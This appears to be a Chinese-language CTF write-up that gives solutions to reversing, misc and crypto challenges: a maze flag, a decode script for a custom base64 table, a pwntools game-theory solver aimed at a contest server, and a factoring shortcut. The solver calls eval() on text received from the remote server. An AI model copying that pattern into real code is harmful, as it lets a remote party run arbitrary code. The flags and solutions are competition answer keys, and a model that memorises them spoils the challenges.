#### [Reverse] babymaze

看图标就是一个pyinstaller的封装。用pyinstxtractor.py解包之后pycdc提取字节码得到内容。

是个迷宫，从3走到2不能走0的地方。

只有几条找到即可。

`SBCTF{bbbbdddaddbbbbcbb}`

#### [Reverse] 八色三月七

base64的另一种实现。

前半部分一样后半部分表换成了一二三四五六七八

```
r = "三月五七月五二月二一月四三月六一月五四月二八月四三月二一月七八月六四月八三月六三月六八月六六月五四月一三月七五月六六月四四月二三月六八月六二月六四月一三月七二月六六月一四月三三月六八月六七月四四月一三月七五月六七月八四月二三月七八月一八月八二月四三月三七月六四月二四月二三月八二月五五月二四月八三月一"
r = r.replace("March7", "=")
table = "一二三四五六七八"
base_table = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/="
for i in range(0, len(r), 3):
    t, s = r[i : i + 3].split("月")
    e = table.find(t) * 8 + table.find(s)
    print(base_table[e], end="")
```

---

### Week4

#### [Misc] ez_game and revenge

一个博弈论。从AtCoder上扒下来的。~~居然还是紫题~~感觉[题解](https://www.luogu.com.cn/problem/solution/AT_agc002_e)比我讲得好就不放我的思路了。放个exp

```
from pwn import *
# context.log_level = "debug"
def solve(n, a):
    a.sort(reverse=True)
    a = [0] + a + [0]
    # print(a)
    for i in range(1, n + 1):
        if i + 1 > a[i + 1]:
            ret = sum(1 for j in range(i + 1, n + 1) if a[j] == i)
            # print(ret, i)
            if ret % 2 != 0 or (a[i] - i) % 2 != 0:
                return "First"
            else:
                return "Second"
    return None
# p = remote("localhost", 10000)
p = remote("47.76.71.50", 20009)
for _ in range(20):
    res = p.recvuntil(b"Your answer: ").decode().replace("Your answer: ", "")
    res = res.split("\n")
    print(res[0].split(" = "))
    n = int(res[0].split(" = ")[1])
    arr = eval(res[1].split(" = ")[1])
    p.send(solve(n, arr) + "\n")
    p.recvuntil("Next one!\n")

print(p.recv(1024).decode())

```

#### [Crypto] ez_pack

由于给的界太小了可以用yafu分解/使用factordb查到p,q。所以直接非预期。

格密码还在学后门应该会写这个题的revenge版。
